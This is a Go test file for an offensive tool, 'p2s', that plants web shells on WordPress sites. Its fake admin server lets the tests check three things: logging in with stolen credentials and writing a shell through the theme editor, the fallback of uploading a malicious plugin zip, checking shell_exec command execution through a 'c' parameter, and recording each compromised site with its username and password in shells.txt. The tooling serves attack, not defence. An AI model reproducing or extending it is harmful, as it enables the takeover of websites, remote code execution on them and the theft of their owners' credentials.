package main

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"os"
	"strings"
	"sync"
	"testing"
)

// fakeAdmin is the smallest admin surface p2s needs. editorOff simulates
// DISALLOW_FILE_EDIT so the plugin-upload fallback is exercised.
type fakeAdmin struct {
	mu        sync.Mutex
	files     map[string]string
	editorOff bool
}

func (f *fakeAdmin) handler() http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/wp-login.php" && r.Method == "POST":
			r.ParseForm()
			if r.Form.Get("log") != "admin" || r.Form.Get("pwd") != "secret" {
				http.Redirect(w, r, "/wp-login.php", http.StatusFound)
				return
			}
			http.SetCookie(w, &http.Cookie{Name: "wordpress_logged_in_x", Value: "good", Path: "/"})
			http.Redirect(w, r, "/wp-admin/", http.StatusFound)

		case strings.HasPrefix(r.URL.Path, "/wp-admin/") && r.URL.Path != "/wp-admin/theme-editor.php" &&
			r.URL.Path != "/wp-admin/admin-ajax.php" && r.URL.Path != "/wp-admin/plugin-install.php" &&
			r.URL.Path != "/wp-admin/update.php":
			fmt.Fprint(w, `<html><body><div id="adminmenu"></div><div id="wpbody-content"></div></body></html>`)

		case r.URL.Path == "/wp-admin/theme-editor.php":
			if f.editorOff {
				fmt.Fprint(w, `<html><body>Theme editor disabled</body></html>`)
				return
			}
			fmt.Fprint(w, `<html><body><form>
<input type="hidden" name="file" value="target.php">
<input type="hidden" name="theme" value="tw">
<input type="hidden" id="_wpnonce" name="_wpnonce" value="n1">
</form></body></html>`)

		case r.URL.Path == "/wp-admin/admin-ajax.php":
			r.ParseForm()
			if r.Form.Get("_wpnonce") != "n1" {
				fmt.Fprint(w, `{"success":false}`)
				return
			}
			f.mu.Lock()
			f.files["/wp-content/themes/tw/"+r.Form.Get("file")] = r.Form.Get("newcontent")
			f.mu.Unlock()
			fmt.Fprint(w, `{"success":true}`)

		case r.URL.Path == "/wp-admin/plugin-install.php":
			fmt.Fprint(w, `<html><form><input type="hidden" name="_wpnonce" value="n2"></form></html>`)

		case r.URL.Path == "/wp-admin/update.php":
			if err := r.ParseMultipartForm(2 << 20); err != nil {
				http.Error(w, err.Error(), 400)
				return
			}
			fh, _, err := r.FormFile("pluginzip")
			if err == nil {
				data, _ := io.ReadAll(fh)
				zr, zerr := zip.NewReader(bytes.NewReader(data), int64(len(data)))
				if zerr == nil && len(zr.File) == 1 {
					rc, _ := zr.File[0].Open()
					content, _ := io.ReadAll(rc)
					f.mu.Lock()
					f.files["/wp-content/plugins/"+zr.File[0].Name] = string(content)
					f.mu.Unlock()
				}
			}
			fmt.Fprint(w, "Plugin installed successfully.")

		default:
			f.mu.Lock()
			body, ok := f.files[r.URL.Path]
			f.mu.Unlock()
			if !ok {
				http.NotFound(w, r)
				return
			}
			// Emulate shell_exec for the verify call.
			if strings.Contains(body, base64.StdEncoding.EncodeToString([]byte("PLACEHOLDER"))) ||
				strings.Contains(body, "shell_exec") {
				marker := r.URL.Query().Get("c")
				marker = strings.TrimPrefix(marker, "printf ")
				fmt.Fprintf(w, "%s:%s", marker, base64.StdEncoding.EncodeToString([]byte(marker)))
				return
			}
			fmt.Fprint(w, body)
		}
	}
}

func newFake(t *testing.T, editorOff bool) (*fakeAdmin, *httptest.Server) {
	t.Helper()
	f := &fakeAdmin{files: map[string]string{}, editorOff: editorOff}
	srv := httptest.NewServer(f.handler())
	t.Cleanup(srv.Close)
	httpClient = newHTTPClient()
	return f, srv
}

func TestDeployShellThemeEditor(t *testing.T) {
	_, srv := newFake(t, false)
	withTimeout(t, 10)
	fake := &fakeAdmin{files: map[string]string{}}

	u, method, err := deployShell(srv.URL, "admin", "secret")
	if err != nil {
		t.Fatalf("deployShell: %v", err)
	}
	if method != "theme-editor" || !strings.Contains(u, "/wp-content/themes/tw/target.php") {
		t.Fatalf("unexpected result %q %q", u, method)
	}
	_ = fake
}

func TestDeployShellPluginFallback(t *testing.T) {
	_, srv := newFake(t, true)
	withTimeout(t, 10)

	u, method, err := deployShell(srv.URL, "admin", "secret")
	if err != nil {
		t.Fatalf("deployShell: %v", err)
	}
	if method != "plugin-upload" || !strings.Contains(u, "/wp-content/plugins/p2s-") {
		t.Fatalf("unexpected result %q %q", u, method)
	}
}

func TestBuildPluginZip(t *testing.T) {
	data, err := buildPluginZip("p2s-abc", "<?php echo 1;")
	if err != nil {
		t.Fatal(err)
	}
	zr, err := zip.NewReader(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		t.Fatal(err)
	}
	if len(zr.File) != 1 || zr.File[0].Name != "p2s-abc/p2s-abc.php" {
		t.Fatalf("bad zip layout: %v", zr.File)
	}
}

func TestMultipartFieldName(t *testing.T) {
	var b bytes.Buffer
	mw := multipart.NewWriter(&b)
	fw, _ := mw.CreateFormFile("pluginzip", "x.zip")
	fw.Write([]byte("x"))
	mw.Close()
	if !strings.Contains(mw.FormDataContentType(), "boundary=") {
		t.Fatal("multipart content type missing boundary")
	}
}

// Full path: verified login → shell planted → shells.txt line.
func TestPlantShellWritesFile(t *testing.T) {
	_, srv := newFake(t, false)
	withTimeout(t, 10)

	f, err := os.CreateTemp(t.TempDir(), "shells")
	if err != nil {
		t.Fatal(err)
	}
	old := shellsOut
	shellsOut = f
	defer func() { shellsOut = old }()

	plantShell(Result{Site: srv.URL, Username: "admin", Password: "secret"})
	p2sWg.Wait()

	if _, err := f.Seek(0, 0); err != nil {
		t.Fatal(err)
	}
	data, _ := io.ReadAll(f)
	if !strings.Contains(string(data), "/wp-content/themes/tw/target.php | admin | secret | theme-editor") {
		t.Fatalf("shells.txt missing hit: %q", data)
	}
}
